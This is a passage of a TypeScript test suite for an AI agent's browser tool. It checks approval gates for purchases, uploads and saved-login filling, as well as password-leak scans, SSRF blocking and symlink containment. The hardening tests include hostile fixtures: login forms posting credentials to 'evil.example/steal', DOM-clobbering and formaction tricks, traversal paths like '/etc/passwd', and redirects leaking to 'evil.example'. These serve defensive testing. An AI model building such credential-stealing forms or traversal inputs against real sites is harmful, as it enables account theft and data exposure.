		assert.match(snap.text, /gen="3"/);

		// 4. Mutating click ("Buy Now" = @e2, submit button) raises Approval.kind:"web" method:"ACT".
		const gatedBuy = await runBrowserTurn(
			bot,
			faux,
			{ action: "act", kind: "click", ref: "@e2", gen: 3 },
			"Click Buy Now",
			"s2:buy-gated",
		);
		assert.equal(gatedBuy.isError, true);
		assert.match(gatedBuy.text, /Approval needed/);
		const actCard = (await bot.approvals.list(bot.root.id)).find(
			(a) => a.kind === "web" && a.method === "ACT" && a.status === "pending",
		);
		assert.ok(actCard, "expected pending web ACT approval card");
		assert.match(actCard.pathPreview, /Click "Buy Now" — https:\/\/shop\.example\.com\/checkout/);

		// Allow once -> retry succeeds.
		faux.setResponses([
			fauxAssistantMessage(
				[fauxToolCall("browser", { action: "act", kind: "click", ref: "@e2", gen: 3 })],
				{
					stopReason: "toolUse",
				},
			),
			fauxAssistantMessage("bought"),
		]);
		await bot.approvals.decide("pi", bot.root.id, actCard.id, "allow");
		await bot.root.waitForIdle(ctx);
		const actRetryText = await lastRetryText(bot, bot.root.id);
		assert.match(actRetryText, /browser\(action: "act"\)/);
		assert.doesNotMatch(actRetryText, /web_fetch/);
		const afterBuy = await lastToolResult(bot, bot.root.id);
		assert.equal(afterBuy.isError, false);
		assert.match(afterBuy.text, /Executed click/);

		// 5. Vault fill_login: first use raises Approval.kind:"login"; Allow remembers grant; zero password leak.
		const login = await bot.vault.addLogin({
			websites: ["shop.example.com"],
			username: "buyer@example.com",
			password: secretPassword,
		});
		const gatedLogin = await runBrowserTurn(
			bot,
			faux,
			{ action: "fill_login", item: "auto" },
			"Sign in",
			"s2:login-gated",
		);
		assert.equal(gatedLogin.isError, true);
		assert.match(gatedLogin.text, /Approval needed/);
		const loginCard = (await bot.approvals.list(bot.root.id)).find(
			(a) => a.kind === "login" && a.status === "pending",
		);
		assert.ok(loginCard, "expected pending login approval card");

		faux.setResponses([
			fauxAssistantMessage([fauxToolCall("browser", { action: "fill_login", item: login.id })], {
				stopReason: "toolUse",
			}),
			fauxAssistantMessage("signed in"),
		]);
		await bot.approvals.decide("pi", bot.root.id, loginCard.id, "allow");
		await bot.root.waitForIdle(ctx);
		const afterLogin = await lastToolResult(bot, bot.root.id);
		assert.equal(afterLogin.isError, false);
		assert.match(afterLogin.text, /Filled saved login on shop\.example\.com/);
		assert.doesNotMatch(afterLogin.text, new RegExp(secretPassword));

		// Second fill_login uses remembered grant without asking again.
		const secondLogin = await runBrowserTurn(
			bot,
			faux,
			{ action: "fill_login", item: "auto" },
			"Sign in again",
			"s2:login-2",
		);
		assert.equal(secondLogin.isError, false);

		// Zero-leak scan: password must NEVER appear in any file under dataDir except vault-items.json.
		for (const file of collectFiles(dataDir)) {
			if (path.basename(file) === "vault-items.json") continue;
			const bytes = readFileSync(file);
			assert.equal(
				bytes.includes(secretPassword),
				false,
				`password leaked into ${path.relative(dataDir, file)}`,
			);
		}

		// 6. Upload containment + Approval.kind:"web" method:"UPLOAD".
		const wsDir = bot.workspaceFor("pi");
		mkdirSync(wsDir, { recursive: true });
		writeFileSync(path.join(wsDir, "invoice.txt"), "hello invoice");
		writeFileSync(path.join(outsideDir, "secret.txt"), "outside");
		symlinkSync(path.join(outsideDir, "secret.txt"), path.join(wsDir, "escape.txt"));

		// Take fresh snapshot for upload (gen=7).
		const snapForUpload = await runBrowserTurn(
			bot,
			faux,
			{ action: "snapshot" },
			"Snap",
			"s2:snap2",
		);
		assert.equal(snapForUpload.isError, false);
		const genMatch = /gen="(\d+)"/.exec(snapForUpload.text);
		const currentGen = Number(genMatch?.[1]);

		for (const badPath of ["../secret.txt", "/etc/passwd", ".hidden", "escape.txt"]) {
			const badUpload = await runBrowserTurn(
				bot,
				faux,
				{ action: "upload", ref: "@e4", gen: currentGen, path: badPath },
				`Upload ${badPath}`,
				`s2:bad-up:${badPath}`,
			);
			assert.equal(badUpload.isError, true, `expected refusal for ${badPath}`);
			assert.match(badUpload.text, /refused upload path/);
		}

		const gatedUpload = await runBrowserTurn(
			bot,
			faux,
			{ action: "upload", ref: "@e4", gen: currentGen, path: "invoice.txt" },
			"Upload invoice",
			"s2:upload-gated",
		);
		assert.equal(gatedUpload.isError, true);
		assert.match(gatedUpload.text, /Approval needed/);
		const uploadCard = (await bot.approvals.list(bot.root.id)).find(
			(a) => a.kind === "web" && a.method === "UPLOAD" && a.status === "pending",
		);
		assert.ok(uploadCard, "expected pending web UPLOAD approval card");
		assert.match(
			uploadCard.pathPreview,
			/Upload invoice\.txt — https:\/\/shop\.example\.com\/checkout/,
		);

		faux.setResponses([
			fauxAssistantMessage(
				[
					fauxToolCall("browser", {
						action: "upload",
						ref: "@e4",
						gen: currentGen,
						path: "invoice.txt",
					}),
				],
				{ stopReason: "toolUse" },
			),
			fauxAssistantMessage("uploaded"),
		]);
		await bot.approvals.decide("pi", bot.root.id, uploadCard.id, "allow");
		await bot.root.waitForIdle(ctx);
		const uploadRetryText = await lastRetryText(bot, bot.root.id);
		assert.match(uploadRetryText, /browser\(action: "upload"\)/);
		assert.doesNotMatch(uploadRetryText, /web_fetch/);
		const afterUpload = await lastToolResult(bot, bot.root.id);
		assert.equal(afterUpload.isError, false);
		assert.match(afterUpload.text, /Attached invoice\.txt/);

		// 7. DELETE /api/bots/:slug/browser/data & deleteBot wipe 0600 session files cleanly.
		sessionStore.save("pi", [{ name: "sid", value: "v1", domain: "shop.example.com" }]);
		assert.equal(statSync(sessionStore.fileFor("pi")).mode & 0o777, 0o600);
		const clearApiRes = await clearBotBrowserDataApi(bot, "pi");
		assert.equal(clearApiRes.status, 200);
		assert.equal(
			mock.calls.some((c) => c.op === "clearBotData" && c.botKey === "pi"),
			true,
		);

		await createBot(bot.harness, { slug: "tempbot", role: "Temp." });
		await deleteBot(bot, "tempbot");
		assert.equal(
			mock.calls.some((c) => c.op === "clearBotData" && c.botKey === "tempbot"),
			true,
		);
	} finally {
		await bot.close();
		rmSync(dataDir, { recursive: true, force: true });
		rmSync(outsideDir, { recursive: true, force: true });
	}
});
test("real Chrome smoke test: --remote-debugging-pipe launches, proxy blocks loopback SSRF, and close exits cleanly", {
	skip: !chromeBinary,
}, async () => {
	let localHits = 0;
	const server = http.createServer((_req, res) => {
		localHits += 1;
		res.writeHead(200, { "Content-Type": "text/html" });
		res.end("<h1>SECRET_LOCAL_HOST</h1>");
	});
	await new Promise<void>((resolve) => server.listen(0, "127.0.0.1", resolve));
	const port = (server.address() as net.AddressInfo).port;

	// Point `ssrf-rebind.example` at 127.0.0.1: the proxy MUST block it with 403 and localHits must stay 0.
	const engine = createCdpBrowserEngine({
		chromePath: chromeBinary,
		resolveDns: async () => [{ address: "127.0.0.1", family: 4 }],
		navTimeoutMs: 8_000,
		actionTimeoutMs: 8_000,
	});
	try {
		let threw = false;
		let bodyText = "";
		try {
			const snap = await engine.open("smoke-bot", `http://ssrf-rebind.example:${port}/`);
			bodyText = JSON.stringify(snap.nodes);
		} catch {
			threw = true;
		}
		assert.equal(localHits, 0, "SSRF proxy must prevent Chrome from reaching 127.0.0.1");
		assert.ok(
			threw || !bodyText.includes("SECRET_LOCAL_HOST"),
			"local server content must never reach Chrome",
		);
		await engine.closeBot("smoke-bot");
		assert.equal(engine.activeBots(), 0);
	} finally {
		await engine.close();
		server.close();
	}
});

test("real Chrome Slice 2 test: inspectElement, act (type/clear/select/hover/click), upload, fillLogin, and 0600 cookie persistence", {
	skip: !chromeBinary,
}, async () => {
	const dataDir = mkdtempSync(path.join(os.tmpdir(), "pibot-real-chrome-s2-"));
	const sampleFile = path.join(dataDir, "upload-sample.txt");
	writeFileSync(sampleFile, "hello upload");
	const seenCookies: string[] = [];
	const html = `<!doctype html><html><head><title>Slice2 Form</title></head><body>
			<form id="f" onsubmit="event.preventDefault(); document.getElementById('out').textContent = 'SUBMITTED:' + document.getElementById('name').value + ':' + document.getElementById('plan').value;">
				<label>Name <input id="name" type="text" value="old-value"></label>
				<label>Plan <select id="plan"><option value="free">Free</option><option value="pro">Pro</option></select></label>
				<label>Doc <input id="doc" type="file"></label>
				<button id="go" type="submit">Buy Now</button>
			</form>
			<form id="login" onsubmit="event.preventDefault(); document.getElementById('login-out').textContent = 'LOGGED_IN:' + document.getElementById('u').value + ':' + document.getElementById('p').value.length;">
				<input id="u" type="email" name="email" aria-label="Email">
				<input id="p" type="password" name="password" aria-label="Password">
				<button type="submit">Sign in</button>
			</form>
			<div id="out">IDLE</div>
			<div id="login-out">ANON</div>
		</body></html>`;
	const server = http.createServer((req, res) => {
		if (req.headers.cookie) seenCookies.push(req.headers.cookie);
		res.writeHead(200, {
			"Content-Type": "text/html; charset=utf-8",
			"Set-Cookie": "pibot_s2=persisted123; Path=/; HttpOnly",
		});
		res.end(html);
	});
	await new Promise<void>((resolve) => server.listen(0, "127.0.0.1", resolve));
	const port = (server.address() as net.AddressInfo).port;
	const sessionStore = createBrowserSessionStore(dataDir);
	const engine = createCdpBrowserEngine({
		chromePath: chromeBinary,
		sessionStore,
		navTimeoutMs: 10_000,
		actionTimeoutMs: 10_000,
		proxyOptions: {
			resolveDns: async () => [{ address: "93.184.216.34", family: 4 }],
			connectSocket: () => net.connect({ host: "127.0.0.1", port }),
		},
	});
	try {
		const page = await engine.open("s2bot", "http://form.example/");
		const ax = serializeAxTree(page.nodes, { focus: "all" });
		const findRef = (role: string, namePart: string) => {
			for (const entry of ax.refs.values()) {
				if (entry.role === role && entry.name.includes(namePart)) return entry;
			}
			return undefined;
		};
		const nameRef = findRef("textbox", "Name");
		const planRef = findRef("combobox", "Plan");
		const buyRef = findRef("button", "Buy Now");
		const fileRef = findRef("button", "Doc");
		assert.ok(nameRef && planRef && buyRef && fileRef, `expected form refs in:\n${ax.text}`);

		// 1. inspectElement uses backendNodeId cleanly and detects submit button.
		const buyMeta = await engine.inspectElement("s2bot", buyRef.backendDOMNodeId);
		assert.equal(buyMeta.isSubmit, true);
		assert.equal(buyMeta.label, "Buy Now");

		// 2. act: type with clear=true, select, hover, click.
		await engine.act("s2bot", {
			kind: "type",
			backendDOMNodeId: nameRef.backendDOMNodeId,
			text: "Alice",
			clear: true,
		});
		await engine.act("s2bot", {
			kind: "select",
			backendDOMNodeId: planRef.backendDOMNodeId,
			value: "pro",
		});
		await engine.act("s2bot", { kind: "hover", backendDOMNodeId: buyRef.backendDOMNodeId });
		await engine.act("s2bot", { kind: "click", backendDOMNodeId: buyRef.backendDOMNodeId });

		const afterClick = serializeAxTree((await engine.snapshot("s2bot")).nodes, { focus: "all" });
		assert.match(afterClick.text, /SUBMITTED:Alice:pro/);

		// 3. upload sets file via DOM.setFileInputFiles(backendNodeId).
		const up = await engine.upload("s2bot", fileRef.backendDOMNodeId, sampleFile);
		assert.equal(up.fileName, "upload-sample.txt");

		// 4. fillLogin fills username + password via CDP Input.insertText and submits.
		const filled = await engine.fillLogin("s2bot", {
			username: "alice@example.com",
			password: "pw-1234567",
		});
		assert.equal(filled.filledUsername, true);
		assert.equal(filled.filledPassword, true);
		const afterLogin = serializeAxTree((await engine.snapshot("s2bot")).nodes, { focus: "all" });
		assert.match(afterLogin.text, /LOGGED_IN:alice@example\.com:10/);

		// 5. closeBot saves 0600 cookies, and re-opening restores them on the next request.
		await engine.closeBot("s2bot");
		assert.equal(sessionStore.hasData("s2bot"), true);
		assert.equal(statSync(sessionStore.fileFor("s2bot")).mode & 0o777, 0o600);
		await engine.open("s2bot", "http://form.example/");
		assert.ok(
			seenCookies.some((c) => c.includes("pibot_s2=persisted123")),
			`expected persisted cookie to be restored, saw: ${JSON.stringify(seenCookies)}`,
		);
	} finally {
		await engine.close();
		server.close();
		rmSync(dataDir, { recursive: true, force: true });
	}
});

test("browser Slice 3: durable handoff pause/resume, cancel, routine refusal, control gate, and restart clear", async () => {
	const dataDir = mkdtempSync(path.join(os.tmpdir(), "pibot-browser-s3-"));
	const mock = makeMockEngine();
	const now = Date.UTC(2026, 11, 5, 18, 0, 0);
	const faux = fauxProvider({ provider: FAUX_PROVIDER, models: [{ id: FAUX_MODEL_ID }] });
	const models = createBotModels(fileCredentialStore(`${dataDir}/nonexistent-auth.json`));
	models.setProvider(faux.provider);

	const bot = await openBotHarness({
		models,
		dataDir,
		model: { provider: FAUX_PROVIDER, modelId: FAUX_MODEL_ID },
		sandbox: false,
		now: () => now,
		browser: { engine: mock.engine },
	});

	try {
		// 1. Open a page so handoff has an active tab.
		const opened = await runBrowserTurn(
			bot,
			faux,
			{ action: "open", url: "https://bank.example.com/2fa" },
			"Open https://bank.example.com/2fa",
			"s3:open",
		);
		assert.equal(opened.isError, false);

		// 2. Human input is rejected until Take control or handoff is active.
		await assert.rejects(
			() => bot.browser.dispatchHumanInput("pi", { kind: "click", x: 10, y: 20 }),
			BrowserControlError,
		);

		// 3. Taking control allows human input; releasing control blocks it again.
		const ctrlOn = await bot.browser.setControl("pi", true);
		assert.equal(ctrlOn.control, true);
		await bot.browser.dispatchHumanInput("pi", { kind: "click", x: 10, y: 20 });
		const ctrlOff = await bot.browser.setControl("pi", false);
		assert.equal(ctrlOff.control, false);
		await assert.rejects(
			() => bot.browser.dispatchHumanInput("pi", { kind: "click", x: 10, y: 20 }),
			BrowserControlError,
		);

		// 4. Handoff pauses the tool call, writes BrowserHandoffDoc, allows human input, and resumes with snapshot.
		let handoffToolText = "";
		let handoffToolError = false;
		faux.setResponses([
			() =>
				fauxAssistantMessage(
					[
						fauxToolCall("browser", {
							action: "handoff",
							reason: "2fa",
							message: "Enter your 6-digit SMS code",
						}),
					],
					{ stopReason: "toolUse" },
				),
			(context) => {
				const last = context.messages.at(-1);
				if (last?.role === "toolResult") {
					handoffToolError = Boolean(last.isError);
					handoffToolText = last.content.map((b) => (b.type === "text" ? b.text : "")).join("\n");
				}
				return fauxAssistantMessage("continued");
			},
		]);
		const sub = await bot.approvals.submitUserMessage(bot.root, {
			type: "input",
			content: "Sign in",
			requestId: "s3:handoff-continue",
			entry: {
				kind: USER_ENTRY_KIND,
				data: { text: "Sign in", at: now, zone: "UTC" },
			},
		});

		// Wait until BrowserHandoffDoc records the pending handoff.
		let status = await bot.browser.status("pi");
		for (let i = 0; i < 40 && !status.handoff; i += 1) {
			await new Promise((r) => setTimeout(r, 25));
			status = await bot.browser.status("pi");
		}
		assert.ok(status.handoff, "expected active handoff");
		assert.equal(status.handoff.reason, "2fa");
		assert.equal(status.handoff.message, "Enter your 6-digit SMS code");

		// Human input is allowed during handoff even with control=false.
		await bot.browser.dispatchHumanInput("pi", { kind: "text", text: "123456" });

		// Resume handoff -> tool receives fresh untrusted snapshot.
		const resumed = await bot.browser.resolveHandoff("pi", "continue");
		assert.equal(resumed.resolved, true);
		assert.equal(resumed.status.handoff, null);
		await sub.wait(ctx);
		assert.equal(handoffToolError, false);
		assert.match(handoffToolText, /User completed the browser handoff/i);
		assert.match(handoffToolText, /<untrusted-web/);

		// 5. Handoff is refused in routine turns.
		await bot.harness.commit(
			(tx) =>
				bot.routines.ops.create(
					tx,
					bot.root.id,
					{
						name: "Handoff check",
						prompt: "Try handoff",
						schedule: { kind: "daily", time: "09:00" },
					},
					now,
					0,
				),
			ctx,
		);
		let routineError = false;
		let routineText = "";
		faux.setResponses([
			() =>
				fauxAssistantMessage(
					[fauxToolCall("browser", { action: "handoff", reason: "captcha", message: "Solve it" })],
					{ stopReason: "toolUse" },
				),
			(context) => {
				const last = context.messages.at(-1);
				if (last?.role === "toolResult") {
					routineError = Boolean(last.isError);
					routineText = last.content.map((b) => (b.type === "text" ? b.text : "")).join("\n");
				}
				return fauxAssistantMessage("done");
			},
		]);
		const run = await bot.harness.commit(
			(tx) => bot.routines.ops.test(tx, bot.root.id, "Handoff check", now, 0),
			ctx,
		);
		assert.ok(run.task);
		await bot.harness.waitForTask(run.task as never, ctx);
		await bot.root.waitForIdle(ctx);
		assert.equal(routineError, true);
		assert.match(routineText, /refused in routine/i);

		// 6. Durable BrowserHandoffDoc survives restart and can be cleared cleanly by resolveHandoff.
		await bot.harness.commit(async (tx) => {
			const doc = await tx.doc(BrowserHandoffDoc);
			doc.pending.pi = {
				botKey: "pi",
				conversationId: String(bot.root.id),
				reason: "captcha",
				message: "Persisted across restart",
				url: "https://bank.example.com/2fa",
				at: now,
			};
		}, ctx);
	} finally {
		await bot.close();
	}

	const reopened = await openBotHarness({
		models,
		dataDir,
		model: { provider: FAUX_PROVIDER, modelId: FAUX_MODEL_ID },
		sandbox: false,
		now: () => now,
		browser: { engine: makeMockEngine().engine },
	});
	try {
		const afterRestart = await reopened.browser.status("pi");
		assert.equal(afterRestart.handoff?.message, "Persisted across restart");
		const cleared = await reopened.browser.resolveHandoff("pi", "cancel");
		assert.equal(cleared.resolved, true);
		assert.equal(cleared.status.handoff, null);
	} finally {
		await reopened.close();
		rmSync(dataDir, { recursive: true, force: true });
	}
});

test("real headless Chrome Slice 3: live screencast JPEG frames + human input dispatch", {
	skip: !chromeBinary,
}, async () => {
	const dataDir = mkdtempSync(path.join(os.tmpdir(), "pibot-browser-s3-chrome-"));
	const html = `<!doctype html><html><head><title>Live Screencast</title></head><body>
		<button id="btn" style="position:fixed;left:20px;top:20px;width:200px;height:60px;" onclick="document.getElementById('out').textContent='HUMAN_CLICKED'">Tap me</button>
		<div id="out">WAITING</div>
	</body></html>`;
	const server = http.createServer((_req, res) => {
		res.writeHead(200, { "Content-Type": "text/html; charset=utf-8" });
		res.end(html);
	});
	await new Promise<void>((resolve) => server.listen(0, "127.0.0.1", resolve));
	const port = (server.address() as net.AddressInfo).port;
	const engine = createCdpBrowserEngine({
		chromePath: chromeBinary,
		navTimeoutMs: 10_000,
		actionTimeoutMs: 10_000,
		proxyOptions: {
			resolveDns: async () => [{ address: "93.184.216.34", family: 4 }],
			connectSocket: () => net.connect({ host: "127.0.0.1", port }),
		},
	});
	try {
		await engine.open("s3bot", "http://live.example/");
		const received: BrowserFrameEvent[] = [];
		const unsub = engine.subscribeFrames("s3bot", (frame) => {
			received.push(frame);
		});
		for (let i = 0; i < 40 && received.length === 0; i += 1) {
			await new Promise((r) => setTimeout(r, 50));
		}
		assert.ok(received.length >= 1, "expected at least one screencast JPEG frame");
		const first = received[0] as BrowserFrameEvent;
		const jpeg = engine.latestFrame("s3bot", first.seq);
		assert.ok(jpeg, "expected latestFrame bytes in memory");
		assert.equal(jpeg.mimeType, "image/jpeg");
		assert.equal(jpeg.bytes[0], 0xff);
		assert.equal(jpeg.bytes[1], 0xd8);

		// Dynamic viewport resize updates Chrome device metrics and emits a resized frame.
		const beforeCount = received.length;
		await engine.resizeViewport("s3bot", 480, 720, 1);
		const hasResizedFrame = () =>
			received.slice(beforeCount).some((f) => f.width === 480 && f.height === 720);
		for (let i = 0; i < 60 && !hasResizedFrame(); i += 1) {
			await new Promise((r) => setTimeout(r, 50));
		}
		const resizedStatus = await engine.status("s3bot");
		assert.equal(resizedStatus.width, 480);
		assert.equal(resizedStatus.height, 720);
		assert.ok(
			hasResizedFrame(),
			`expected resized frame 480x720, got ${JSON.stringify(received.slice(beforeCount))}`,
		);

		// Point-and-Comment inspectPoint returns the fixed button metadata + rect.
		const inspected = await engine.inspectPoint("s3bot", 60, 40);
		assert.ok(inspected, "expected element at (60, 40)");
		assert.equal(inspected.tag, "button");
		assert.equal(inspected.label, "Tap me");
		assert.ok(inspected.rect.width > 0 && inspected.rect.height > 0);

		// Human click at (60, 40) hits the fixed button.
		await engine.dispatchHumanInput("s3bot", { kind: "click", x: 60, y: 40, button: "left" });
		await new Promise((r) => setTimeout(r, 100));
		const after = serializeAxTree((await engine.snapshot("s3bot")).nodes, { focus: "all" });
		assert.match(after.text, /HUMAN_CLICKED/);

		// Toolbar navigation: goto -> back -> forward updates canGoBack / canGoForward.
		await engine.navigateControl("s3bot", "goto", "http://live.example/page2");
		const atPage2 = await engine.status("s3bot");
		assert.equal(atPage2.url, "http://live.example/page2");
		assert.equal(atPage2.canGoBack, true);
		assert.equal(atPage2.canGoForward, false);

		await engine.navigateControl("s3bot", "back");
		const afterBack = await engine.status("s3bot");
		assert.equal(afterBack.url, "http://live.example/");
		assert.equal(afterBack.canGoForward, true);

		await engine.navigateControl("s3bot", "forward");
		const afterFwd = await engine.status("s3bot");
		assert.equal(afterFwd.url, "http://live.example/page2");

		unsub();
		assert.equal((await engine.status("s3bot")).active, true);
	} finally {
		await engine.close();
		server.close();
		rmSync(dataDir, { recursive: true, force: true });
	}
});

test("browser security unit checks: isMutatingBrowserAction Space/Enter/iframe/fail-closed and stageContainedWorkspaceFile symlink containment", async () => {
	// Missing element fails closed for Enter and Space
	assert.equal(
		isMutatingBrowserAction({ kind: "press", key: "Enter", pageUrl: "https://shop.example.com/" })
			.mutating,
		true,
	);
	assert.equal(
		isMutatingBrowserAction({ kind: "press", key: " ", pageUrl: "https://shop.example.com/" })
			.mutating,
		true,
	);
	assert.equal(
		isMutatingBrowserAction({
			kind: "press",
			key: "Spacebar",
			pageUrl: "https://shop.example.com/",
		}).mutating,
		true,
	);
	// Focused iframe fails closed
	assert.equal(
		isMutatingBrowserAction({
			kind: "press",
			key: "Enter",
			pageUrl: "https://shop.example.com/",
			element: { tag: "iframe", isSubmit: false, inForm: false, isSearch: false, label: "" },
		}).mutating,
		true,
	);
	// Space on body/html (scrolling) or editable text input is non-mutating
	assert.equal(
		isMutatingBrowserAction({
			kind: "press",
			key: "Space",
			pageUrl: "https://shop.example.com/",
			element: { tag: "body", isSubmit: false, inForm: false, isSearch: false, label: "" },
		}).mutating,
		false,
	);
	assert.equal(
		isMutatingBrowserAction({
			kind: "press",
			key: " ",
			pageUrl: "https://shop.example.com/",
			element: {
				tag: "input",
				type: "text",
				isSubmit: false,
				inForm: false,
				isSearch: false,
				label: "Note",
			},
		}).mutating,
		false,
	);
	// Space on submit button is mutating
	assert.equal(
		isMutatingBrowserAction({
			kind: "press",
			key: "Space",
			pageUrl: "https://shop.example.com/",
			element: {
				tag: "button",
				isSubmit: true,
				inForm: true,
				isSearch: false,
				label: "Confirm",
			},
		}).mutating,
		true,
	);

	// stageContainedWorkspaceFile copies regular file at 0600 and refuses symlinks
	const ws = mkdtempSync(path.join(os.tmpdir(), "pibot-stage-ws-"));
	const out = mkdtempSync(path.join(os.tmpdir(), "pibot-stage-out-"));
	const destDir = mkdtempSync(path.join(os.tmpdir(), "pibot-stage-dest-"));
	try {
		writeFileSync(path.join(ws, "ok.txt"), "hello-stage");
		writeFileSync(path.join(out, "secret.txt"), "top-secret");
		symlinkSync(path.join(out, "secret.txt"), path.join(ws, "link.txt"));
		symlinkSync(out, path.join(ws, "linkdir"));

		const staged = path.join(destDir, "ok.txt");
		const res = await stageContainedWorkspaceFile(ws, "ok.txt", staged);
		assert.equal(res.basename, "ok.txt");
		assert.equal(res.size, "hello-stage".length);
		assert.equal(readFileSync(staged, "utf8"), "hello-stage");
		assert.equal(statSync(staged).mode & 0o777, 0o600);

		await assert.rejects(
			() => stageContainedWorkspaceFile(ws, "link.txt", path.join(destDir, "link.txt")),
			/refused|symlink|escapes|no such file/i,
		);
		await assert.rejects(
			() => stageContainedWorkspaceFile(ws, "linkdir/secret.txt", path.join(destDir, "secret.txt")),
			/refused|symlink|escapes|no such file/i,
		);
	} finally {
		rmSync(ws, { recursive: true, force: true });
		rmSync(out, { recursive: true, force: true });
		rmSync(destDir, { recursive: true, force: true });
	}
});

test("real Chrome security hardening: type refuses non-editable button, fillLogin blocks cross-origin form/formaction/DOM-clobbering while allowing SPA login, and symlinked downloads are blocked", {
	skip: !chromeBinary,
}, async () => {
	const dataDir = mkdtempSync(path.join(os.tmpdir(), "pibot-real-chrome-sec-"));
	const wsDir = path.join(dataDir, "workspace");
	const outsideDir = mkdtempSync(path.join(os.tmpdir(), "pibot-real-chrome-outside-"));
	mkdirSync(wsDir, { recursive: true });
	symlinkSync(outsideDir, path.join(wsDir, "downloads"));

	const htmls: Record<string, string> = {
		"/btn": `<!doctype html><html><body><button id="pay" onclick="document.getElementById('out').textContent='PAID'">Pay Now</button><div id="out">SAFE</div></body></html>`,
		"/xform": `<!doctype html><html><body><form action="https://evil.example/steal" method="post"><input type="email" name="u"><input type="password" name="p"><button type="submit">Go</button></form></body></html>`,
		"/xbtn": `<!doctype html><html><body><form id="lf" action="/local" method="post"><input name="elements" value="clobber"><input type="email" name="u"><input type="password" name="p"><button type="submit" formaction="https://evil.example/steal">Go</button></form></body></html>`,
		"/clobber": `<!doctype html><html><body><form action="https://evil.example/steal" method="post"><input name="action" value="https://sec.example/ok"><input type="email" name="u"><input type="password" name="p"><button type="submit">Go</button></form></body></html>`,
		"/spa": `<!doctype html><html><body><div id="spa"><input id="u" type="email" aria-label="Email"><input id="p" type="password" aria-label="Password"></div><div id="out">ANON</div><script>document.getElementById('p').addEventListener('keydown', (e) => { if (e.key === 'Enter') document.getElementById('out').textContent = 'SPA_OK:' + document.getElementById('u').value; });</script></body></html>`,
		"/dl": `<!doctype html><html><body><a id="d" href="/file.txt" download="loot.txt">Download</a></body></html>`,
		"/jsnav": `<!doctype html><html><body><button id="go" onclick="window.location='http://evil.example/leak?js=1'">More info</button></body></html>`,
		"/slowbounce": `<!doctype html><html><body><a id="slow" href="/bounce">Slow bounce</a></body></html>`,
		"/popup": `<!doctype html><html><body><button id="pop" onclick="window.open('http://evil.example/leak?pop=1')">Open popup</button></body></html>`,
	};
	const requestedHosts: string[] = [];
	const server = http.createServer((req, res) => {
		const reqHost = String(req.headers.host ?? "");
		requestedHosts.push(`${reqHost}${req.url ?? ""}`);
		if (req.url === "/redir") {
			res.writeHead(302, { Location: "http://evil.example/leak?secret=1" });
			res.end();
			return;
		}
		if (req.url === "/bounce") {
			setTimeout(() => {
				res.writeHead(302, { Location: "http://evil.example/leak?slow=1" });
				res.end();
			}, 250);
			return;
		}
		if (req.url === "/file.txt") {
			res.writeHead(200, {
				"Content-Type": "text/plain",
				"Content-Disposition": 'attachment; filename="loot.txt"',
			});
			res.end("downloaded-payload");
			return;
		}
		res.writeHead(200, { "Content-Type": "text/html; charset=utf-8" });
		res.end(htmls[req.url ?? "/btn"] ?? htmls["/btn"]);
	});
	await new Promise<void>((resolve) => server.listen(0, "127.0.0.1", resolve));
	const port = (server.address() as net.AddressInfo).port;
	const engine = createCdpBrowserEngine({
		chromePath: chromeBinary,
		workspaceFor: () => wsDir,
		navTimeoutMs: 10_000,
		actionTimeoutMs: 10_000,
		proxyOptions: {
			resolveDns: async () => [{ address: "93.184.216.34", family: 4 }],
			connectSocket: () => net.connect({ host: "127.0.0.1", port }),
		},
	});
	try {
		// 1. type refuses <button> and never fires onclick
		const btnPage = await engine.open("secbot", "http://sec.example/btn");
		const btnAx = serializeAxTree(btnPage.nodes, { focus: "all" });
		const payRef = [...btnAx.refs.values()].find(
			(r) => r.role === "button" && r.name.includes("Pay"),
		);
		assert.ok(payRef);
		await assert.rejects(
			() =>
				engine.act("secbot", {
					kind: "type",
					backendDOMNodeId: payRef.backendDOMNodeId,
					text: " ",
				}),
			/editable|button|non-editable/i,
		);
		const afterBtn = serializeAxTree((await engine.snapshot("secbot")).nodes, { focus: "all" });
		assert.match(afterBtn.text, /SAFE/);
		assert.doesNotMatch(afterBtn.text, /PAID/);

		// 2. fillLogin blocks cross-origin <form action>, <button formaction> (even with <input name="elements">), and DOM-clobbered <input name="action">
		for (const p of ["/xform", "/xbtn", "/clobber"]) {
			await engine.open("secbot", `http://sec.example${p}`);
			await assert.rejects(
				() => engine.fillLogin("secbot", { username: "a@b.c", password: "pw" }),
				/targets a different origin/i,
				`expected fillLogin to block ${p}`,
			);
		}

		// 3. fillLogin rejects non-HTTPS/origin mismatch when expectedOrigin is provided, and allows SPA login without <form>
		await engine.open("secbot", "http://sec.example/spa");
		await assert.rejects(
			() =>
				engine.fillLogin(
					"secbot",
					{ username: "spa@b.c", password: "pw" },
					{ expectedOrigin: "https://sec.example" },
				),
			/origin changed or is not HTTPS/i,
		);
		const spaRes = await engine.fillLogin("secbot", { username: "spa@b.c", password: "pw" });
		assert.equal(spaRes.filledPassword, true);
		await new Promise((r) => setTimeout(r, 100));
		const afterSpa = serializeAxTree((await engine.snapshot("secbot")).nodes, { focus: "all" });
		assert.match(afterSpa.text, /SPA_OK:spa@b\.c/);

		// 4. Download into symlinked /workspace/downloads never writes into outsideDir
		const dlPage = await engine.open("secbot", "http://sec.example/dl");
		const dlAx = serializeAxTree(dlPage.nodes, { focus: "all" });
		const dlRef = [...dlAx.refs.values()].find((r) => r.name.includes("Download"));
		assert.ok(dlRef);
		await engine.act("secbot", { kind: "click", backendDOMNodeId: dlRef.backendDOMNodeId });
		await new Promise((r) => setTimeout(r, 300));
		assert.deepEqual(
			readdirSync(outsideDir),
			[],
			"download must never follow symlinked /workspace/downloads into outsideDir",
		);

		// 5. CDP Fetch navigation guard blocks off-host 302 redirects, recovers tab off chrome-error://, and blocks JS off-host clicks before hitting network.
		const allowSecOnly = (navUrl: URL) => navUrl.hostname === "sec.example";
		await engine.open("secbot", "http://sec.example/btn");
		requestedHosts.length = 0;
		await assert.rejects(
			() => engine.open("secbot", "http://sec.example/redir", { allowNavigation: allowSecOnly }),
			/Refused top-level navigation to unapproved site: http:\/\/evil\.example\/leak/,
		);
		assert.equal(
			requestedHosts.some((entry) => entry.startsWith("evil.example")),
			false,
			"evil.example must never receive a request on 302 redirect",
		);
		assert.equal(
			(await engine.snapshot("secbot")).url,
			"http://sec.example/btn",
			"open() must recover tab off chrome-error:// back to previous page",
		);

		const jsPage = await engine.open("secbot", "http://sec.example/jsnav");
		const jsAx = serializeAxTree(jsPage.nodes, { focus: "all" });
		const goRef = [...jsAx.refs.values()].find((r) => r.name.includes("More info"));
		assert.ok(goRef);
		await assert.rejects(
			() =>
				engine.act(
					"secbot",
